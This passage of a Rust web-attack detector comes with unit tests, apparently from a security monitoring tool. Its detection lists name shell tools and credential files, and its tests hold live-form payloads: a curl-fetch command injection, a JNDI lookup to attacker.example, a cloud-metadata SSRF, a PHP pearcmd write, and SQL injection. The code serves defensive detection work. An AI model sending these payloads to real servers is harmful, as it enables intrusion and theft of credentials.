        ("/wp-config.php", ProbeFamily::EnvFile),
        ("/.git", ProbeFamily::GitExposure),
        ("/.svn", ProbeFamily::SvnExposure),
        ("wc.db", ProbeFamily::SvnExposure),
        (".svn-base", ProbeFamily::SvnExposure),
        ("wp-admin", ProbeFamily::WordpressAdmin),
        ("phpmyadmin", ProbeFamily::PhpMyAdmin),
        ("/adminer.php", ProbeFamily::PhpMyAdmin),
        ("/phpinfo.php", ProbeFamily::ServerStatus),
        ("boaform", ProbeFamily::BoaForm),
        ("actuator", ProbeFamily::Actuator),
        ("server-status", ProbeFamily::ServerStatus),
        ("/etc/passwd", ProbeFamily::PathTraversal),
        ("../", ProbeFamily::PathTraversal),
        ("cgi-bin", ProbeFamily::GenericCgi),
    ] {
        if normalized.contains(marker) {
            return Some(ProbeSignature { family });
        }
    }
    None
}

struct NormalizedPath {
    raw: String,
    decoded: String,
    spaced: String,
}

impl NormalizedPath {
    fn new(path: &str) -> Self {
        let raw = path.to_ascii_lowercase();
        // Perform 2-pass percent decoding to defeat double-encoded evasion (%252e%252e%252f, %2527, etc.)
        let pass1 = percent_decode_lossy(path);
        let decoded = percent_decode_lossy(&pass1).to_ascii_lowercase();
        let spaced = decoded.replace('+', " ").replace("/**/", " ");
        Self {
            raw,
            decoded,
            spaced,
        }
    }

    fn contains(&self, marker: &str) -> bool {
        self.raw.contains(marker) || self.decoded.contains(marker)
    }

    fn contains_command_payload(&self) -> bool {
        has_shell_expansion(&self.spaced) || has_command_after_shell_operator(&self.spaced)
    }

    fn contains_php_config_injection_payload(&self) -> bool {
        let value = &self.spaced;
        let pearcmd_config_create = self.contains("pearcmd") && self.contains("config-create");
        let traversal_php_write = has_path_traversal(value)
            && has_php_code_marker(value)
            && (value.contains("/tmp/") || value.contains("config-create"));
        pearcmd_config_create || traversal_php_write
    }

    fn contains_lfi_file_read_payload(&self) -> bool {
        has_path_traversal(&self.spaced)
            && [
                "/etc/passwd",
                "/etc/shadow",
                "/proc/self/environ",
                "/proc/self/cmdline",
                "/windows/win.ini",
            ]
            .iter()
            .any(|marker| self.spaced.contains(marker))
    }

    fn contains_php_stream_wrapper_payload(&self) -> bool {
        [
            "php://filter",
            "php://input",
            "data://text",
            "expect://",
            "phar://",
            "zip://",
        ]
        .iter()
        .any(|marker| self.spaced.contains(marker))
    }

    fn contains_java_jndi_payload(&self) -> bool {
        self.spaced.contains("${jndi:")
            || self.spaced.contains("$%7bjndi:")
            || self.spaced.contains("%24%7bjndi:")
    }

    fn contains_ssrf_metadata_payload(&self) -> bool {
        self.spaced.contains("metadata.google.internal")
            || self.spaced.contains("metadata/computemetadata/v1")
            || (self.spaced.contains("169.254.169.254")
                && (self.spaced.contains("metadata") || self.spaced.contains("latest")))
            || (self.spaced.contains("100.100.100.200")
                && (self.spaced.contains("metadata") || self.spaced.contains("latest")))
    }

    fn contains_template_injection_payload(&self) -> bool {
        let value = &self.spaced;
        (value.contains("{{") && value.contains("}}") && has_template_expression_marker(value))
            || value.contains("<%=7*7%>")
            || value.contains("${7*7}")
    }

    fn contains_deserialization_payload(&self) -> bool {
        [
            "ysoserial",
            "commonscollections",
            "java.util.priorityqueue",
            "ro0ab",
            "aced0005",
        ]
        .iter()
        .any(|marker| self.spaced.contains(marker))
    }

    fn contains_sql_payload(&self) -> bool {
        self.spaced.contains(" or 1=1")
            || self.spaced.contains("' or '1'='1")
            || self.spaced.contains("union select")
            || self.spaced.contains("union all select")
            || self.spaced.contains("into outfile")
            || self.spaced.contains("into dumpfile")
            || self.spaced.contains("load_file(")
            || self.spaced.contains("sleep(")
            || self.spaced.contains("pg_sleep(")
            || self.spaced.contains("waitfor delay")
            || self.spaced.contains("benchmark(")
            || self.spaced.contains("extractvalue(")
            || self.spaced.contains("updatexml(")
    }

    fn contains_xss_payload(&self) -> bool {
        self.spaced.contains("<script")
            || self.spaced.contains("javascript:alert(")
            || self.spaced.contains("onerror=alert(")
            || self.spaced.contains("<svg/onload=")
            || self.spaced.contains("<img src=x onerror=")
    }

    fn contains_xxe_payload(&self) -> bool {
        self.spaced.contains("<!entity")
            || (self.spaced.contains("<!doctype") && self.spaced.contains("system"))
    }

    fn contains_crlf_payload(&self) -> bool {
        self.raw.contains("%0d%0aset-cookie:")
            || self.raw.contains("%0d%0alocation:")
            || self.decoded.contains("\r\nset-cookie:")
            || self.decoded.contains("\r\nlocation:")
    }

    fn contains_rce_framework_payload(&self) -> bool {
        [
            "invokefunction&function=call_user_func",
            "s=index/\\think\\",
            "s=index/think/",
            "allow_url_include=on",
            "auto_prepend_file=php://",
            "/console/login/loginform.jsp",
            "/solr/admin/cores",
        ]
        .iter()
        .any(|marker| self.spaced.contains(marker))
    }
}

fn has_path_traversal(value: &str) -> bool {
    value.contains("../") || value.contains("..\\") || value.contains("%2e%2e")
}

fn has_php_code_marker(value: &str) -> bool {
    value.contains("<?")
        && [
            "echo",
            "eval",
            "assert",
            "system",
            "shell_exec",
            "passthru",
            "md5",
            "file_put_contents",
            "base64_decode",
        ]
        .iter()
        .any(|token| value.contains(token))
}

fn has_template_expression_marker(value: &str) -> bool {
    [
        "7*7",
        "config.",
        "self.__",
        "__class__",
        "__mro__",
        "request.application",
    ]
    .iter()
    .any(|marker| value.contains(marker))
}

fn has_shell_expansion(value: &str) -> bool {
    has_command_after_marker(value, "$(") || has_command_after_marker(value, "`")
}

fn has_command_after_shell_operator(value: &str) -> bool {
    [";", "|", "&&"]
        .iter()
        .any(|operator| command_after_operator(value, operator))
}

fn command_after_operator(value: &str, operator: &str) -> bool {
    value.split(operator).skip(1).any(|tail| {
        tail.split(|ch: char| ch.is_whitespace() || ch == '/' || ch == '&' || ch == '|')
            .filter(|token| !token.is_empty())
            .take(3)
            .any(is_shell_command_token)
    })
}

fn has_command_after_marker(value: &str, marker: &str) -> bool {
    value.split(marker).skip(1).any(|tail| {
        tail.split(|ch: char| {
            ch.is_whitespace()
                || matches!(
                    ch,
                    '/' | '&' | '|' | ';' | ')' | '(' | '"' | '\'' | '`' | '<' | '>'
                )
        })
        .filter(|token| !token.is_empty())
        .take(3)
        .any(is_shell_command_token)
    })
}

fn is_shell_command_token(token: &str) -> bool {
    matches!(
        token,
        "curl" | "wget" | "bash" | "sh" | "nc" | "ncat" | "id" | "whoami" | "uname" | "cat"
    )
}

fn percent_decode_lossy(value: &str) -> String {
    let bytes = value.as_bytes();
    let mut decoded = Vec::with_capacity(bytes.len());
    let mut index = 0;
    while index < bytes.len() {
        if bytes[index] == b'%' && index + 2 < bytes.len() {
            if let (Some(high), Some(low)) =
                (hex_value(bytes[index + 1]), hex_value(bytes[index + 2]))
            {
                decoded.push((high << 4) | low);
                index += 3;
                continue;
            }
        }
        decoded.push(bytes[index]);
        index += 1;
    }
    String::from_utf8_lossy(&decoded).into_owned()
}

fn hex_value(value: u8) -> Option<u8> {
    match value {
        b'0'..=b'9' => Some(value - b'0'),
        b'a'..=b'f' => Some(value - b'a' + 10),
        b'A'..=b'F' => Some(value - b'A' + 10),
        _ => None,
    }
}

#[cfg(test)]
mod tests {
    use super::{
        contains_attack_payload, is_probe_path, probe_family_blocks_on_single_attempt,
        probe_family_is_exploit, ProbeFamily, WebDetector,
    };
    use crate::detectors::{DetectContext, Detector};
    use sentinel_core::{RawEvent, SentinelConfig, Severity};
    use std::sync::Arc;

    #[test]
    fn recognizes_common_web_probe_paths() {
        assert!(is_probe_path("/.env"));
        assert!(is_probe_path(
            "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php"
        ));
        assert!(contains_attack_payload("/index.php?q=1%20union%20select"));
        assert!(!is_probe_path("/assets/app.css"));
    }

    #[test]
    fn web_error_burst_threshold_is_configurable() {
        let mut config = SentinelConfig::default();
        config.web.error_burst_threshold = 3;
        let ctx = DetectContext::new(Arc::new(config));
        let events = vec![
            access_error("203.0.113.10", "/missing-1"),
            access_error("203.0.113.10", "/missing-2"),
            access_error("203.0.113.10", "/missing-3"),
            access_error("203.0.113.11", "/missing-1"),
            access_error("203.0.113.11", "/missing-2"),
        ];

        let findings = WebDetector.detect(&events, &ctx);

        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "WEB-002");
        assert_eq!(findings[0].subject, "203.0.113.10");
    }

    #[test]
    fn web_probe_paths_are_aggregated_by_source_ip() {
        let ctx = DetectContext::new(Arc::new(SentinelConfig::default()));
        let events = vec![
            access_error(
                "198.51.100.7",
                "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
            ),
            access_error(
                "198.51.100.7",
                "/blog/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
            ),
            access_error(
                "198.51.100.7",
                "/workspace/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
            ),
            access_event("198.51.100.7", "GET", "/.env", "200"),
        ];

        let findings = WebDetector.detect(&events, &ctx);

        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "WEB-001");
        assert_eq!(findings[0].severity, Severity::High);
        assert!(findings[0]
            .evidence
            .iter()
            .any(|item| item.key == "request_count" && item.value == "4"));
        assert!(findings[0]
            .evidence
            .iter()
            .any(|item| { item.key == "probe_families" && item.value.contains("env_file") }));
        assert!(findings[0].evidence.iter().any(|item| {
            item.key == "response_profiles" && item.value.contains("successful_response")
        }));
        assert_eq!(
            findings[0]
                .evidence
                .iter()
                .find(|item| item.key == "probe_family")
                .map(|item| item.value.as_str()),
            Some("env_file")
        );
    }

    #[test]
    fn unresolved_trusted_proxy_sources_are_suppressed_by_default() {
        let ctx = DetectContext::new(Arc::new(SentinelConfig::default()));
        let event = access_event("172.70.12.9", "GET", "/.env", "404")
            .with_field("source_is_trusted_proxy", "true")
            .with_field("proxy_source_unresolved", "true");

        let findings = WebDetector.detect(&[event], &ctx);

        assert!(findings.is_empty());
    }

    #[test]
    fn encoded_command_payload_is_classified_without_flagging_normal_query() {
        let ctx = DetectContext::new(Arc::new(SentinelConfig::default()));
        let malicious = access_event(
            "203.0.113.40",
            "GET",
            "/index.php?x=%3Bcurl%20http://203.0.113.9/a.sh",
            "404",
        );
        let normal = access_event("203.0.113.41", "GET", "/search?q=curling+club", "404");
        let quoted_query = access_event("203.0.113.42", "GET", "/search?q=%60example%60", "404");

        let findings = WebDetector.detect(&[malicious, normal, quoted_query], &ctx);

        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "WEB-001");
        assert!(findings[0]
            .evidence
            .iter()
            .any(|item| { item.key == "probe_family" && item.value == "command_injection" }));
    }

    #[test]
    fn pearcmd_php_config_injection_is_high_confidence_exploit() {
        let ctx = DetectContext::new(Arc::new(SentinelConfig::default()));
        let event = access_event(
            "203.0.113.50",
            "GET",
            "/index.php?lang=../../../../../../../../usr/local/lib/php/pearcmd&+config-create+/&/<?echo(md5(\\x22hi\\x22));?>+/tmp/index1.php",
            "404",
        );

        let findings = WebDetector.detect(&[event], &ctx);

        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "WEB-001");
        assert_eq!(findings[0].severity, Severity::Medium);
        assert!(findings[0]
            .evidence
            .iter()
            .any(|item| { item.key == "probe_family" && item.value == "php_config_injection" }));
    }

    #[test]
    fn high_confidence_web_exploit_families_are_classified() {
        let ctx = DetectContext::new(Arc::new(SentinelConfig::default()));
        let cases = [
            ("/download?file=../../../../etc/passwd", "lfi_file_read"),
            (
                "/index.php?page=php://filter/convert.base64-encode/resource=config.php",
                "php_stream_wrapper",
            ),
            (
                "/?q=${jndi:ldap://attacker.example/a}",
                "java_jndi_injection",
            ),
            (
                "/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/",
                "ssrf_metadata",
            ),
            ("/search?q={{7*7}}", "template_injection"),
            ("/api?payload=ysoserial", "deserialization_probe"),
        ];

        for (path, family) in cases {
            let findings =
                WebDetector.detect(&[access_event("203.0.113.60", "GET", path, "404")], &ctx);

            assert_eq!(findings.len(), 1, "path should be classified: {path}");
            assert_eq!(findings[0].rule_id, "WEB-001");
            assert_eq!(findings[0].severity, Severity::Medium);
            assert!(findings[0]
                .evidence
                .iter()
                .any(|item| { item.key == "probe_family" && item.value == family }));
        }
    }

    #[test]
    fn active_response_probe_family_policy_is_owned_by_web_rules() {
        assert!(probe_family_is_exploit("lfi_file_read"));
        assert!(probe_family_blocks_on_single_attempt("lfi_file_read"));
        assert!(probe_family_is_exploit("template_injection"));
        assert!(!probe_family_blocks_on_single_attempt("template_injection"));
        assert!(!probe_family_is_exploit("env_file"));
        assert!(!probe_family_blocks_on_single_attempt("env_file"));
        assert!(!probe_family_is_exploit("unknown_family"));
    }

    #[test]
    fn probe_family_ids_round_trip() {
        for family in [
            ProbeFamily::EnvFile,
            ProbeFamily::GitExposure,
            ProbeFamily::PhpUnitEvalStdin,
            ProbeFamily::CgiShellTraversal,
            ProbeFamily::CommandInjection,
            ProbeFamily::PhpConfigInjection,
            ProbeFamily::LfiFileRead,
            ProbeFamily::PhpStreamWrapper,
            ProbeFamily::JavaJndiInjection,
            ProbeFamily::SsrfMetadata,
            ProbeFamily::TemplateInjection,
            ProbeFamily::DeserializationProbe,
            ProbeFamily::SqlInjection,
            ProbeFamily::PathTraversal,
            ProbeFamily::PhpMyAdmin,
            ProbeFamily::WordpressAdmin,
            ProbeFamily::BoaForm,
            ProbeFamily::Actuator,
            ProbeFamily::ServerStatus,
            ProbeFamily::GenericCgi,
        ] {
            assert_eq!(ProbeFamily::from_id(family.id()), Some(family));
        }
    }

    #[test]
    fn successful_sensitive_probe_is_high_value() {
        let ctx = DetectContext::new(Arc::new(SentinelConfig::default()));
        let event = access_event("203.0.113.20", "GET", "/.env", "200");

        let findings = WebDetector.detect(&[event], &ctx);

        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "WEB-001");
        assert_eq!(findings[0].severity, Severity::High);
    }

    #[test]
    fn exploit_payload_probe_aggregates_as_medium_when_rejected() {
        let ctx = DetectContext::new(Arc::new(SentinelConfig::default()));
        let events = vec![
            access_event(
                "203.0.113.30",
                "POST",
                "/cgi-bin/.%2e/.%2e/.%2e/bin/sh",
                "400",
            ),
            access_event(
                "203.0.113.30",
                "POST",
                "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh",
                "400",
            ),
        ];

        let findings = WebDetector.detect(&events, &ctx);

        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "WEB-001");
        assert_eq!(findings[0].severity, Severity::Medium);
        assert!(findings[0]
            .evidence
            .iter()
            .any(|item| { item.key == "probe_family" && item.value == "cgi_shell_traversal" }));
    }

    fn access_error(ip: &str, path: &str) -> RawEvent {
        access_event(ip, "GET", path, "404")
    }

    fn access_event(ip: &str, method: &str, path: &str, status: &str) -> RawEvent {
        RawEvent::new("web", "web_access")
            .with_field("ip", ip)
            .with_field("method", method)
            .with_field("path", path)
            .with_field("status", status)
            .with_field("log_source", "/var/log/nginx/access.log")
    }

    #[test]
    fn waf_v014_detects_double_encoded_evasion_auth_bruteforce_bad_ua_and_bulk_exfil() {
        let ctx = DetectContext::new(Arc::new(SentinelConfig::default()));

        // 1. Double-encoded path traversal (%252e%252e%252f) + SQL comment bypass (union/**/select)
        let ev_evade = access_event(
            "198.51.100.41",
            "GET",
            "/files/%252e%252e%252f%252e%252e%252fetc/passwd",
            "403",
        );
        let ev_sqli = access_event(
            "198.51.100.42",
            "GET",
            "/search?q=1+union/**/select+password+from+users",
            "200",
        );
        let f_evade = WebDetector.detect(&[ev_evade], &ctx);
        assert!(f_evade.iter().any(|f| f.rule_id == "WEB-001"));
        let f_sqli = WebDetector.detect(&[ev_sqli], &ctx);
        assert!(f_sqli
            .iter()
            .any(|f| f.rule_id == "WEB-001" && f.severity == Severity::High));

        // 2. WEB-004: Web/API auth brute-force (12 POST /login returning 401)
        let auth_events: Vec<RawEvent> = (0..12)
            .map(|_| access_event("198.51.100.43", "POST", "/api/v2/auth/login", "401"))
            .collect();
        let f_auth = WebDetector.detect(&auth_events, &ctx);
        assert!(f_auth
            .iter()
            .any(|f| f.rule_id == "WEB-004" && f.severity == Severity::High));

        // 3. WEB-005: Offensive scanner / WebShell UA
        let ua_event = access_event("198.51.100.44", "GET", "/", "200")
            .with_field("user_agent", "sqlmap/1.8.4#stable (https://sqlmap.org)");
        let f_ua = WebDetector.detect(&[ua_event], &ctx);
        assert!(f_ua
            .iter()
            .any(|f| f.rule_id == "WEB-005" && f.severity == Severity::High));

        // 4. WEB-006: Bulk API data exfiltration (>=30 requests, >=50MiB) while ignoring static media
        let exfil_events: Vec<RawEvent> = (0..32)
            .map(|i| {
                access_event("45.33.12.45", "GET", &format!("/api/v1/users/export?page={i}"), "200")
                    .with_field("bytes_sent", (2 * 1024 * 1024).to_string())
            })
            .collect();
        let f_exfil = WebDetector.detect(&exfil_events, &ctx);
        assert!(f_exfil
            .iter()
            .any(|f| f.rule_id == "WEB-006" && f.severity == Severity::High));

        let media_events: Vec<RawEvent> = (0..35)
            .map(|i| {
                access_event("45.33.12.46", "GET", &format!("/api/media/video_{i}.mp4"), "200")
                    .with_field("bytes_sent", (5 * 1024 * 1024).to_string())
            })
            .collect();
        let f_media = WebDetector.detect(&media_events, &ctx);
        assert!(!f_media.iter().any(|f| f.rule_id == "WEB-006"));
    }
}
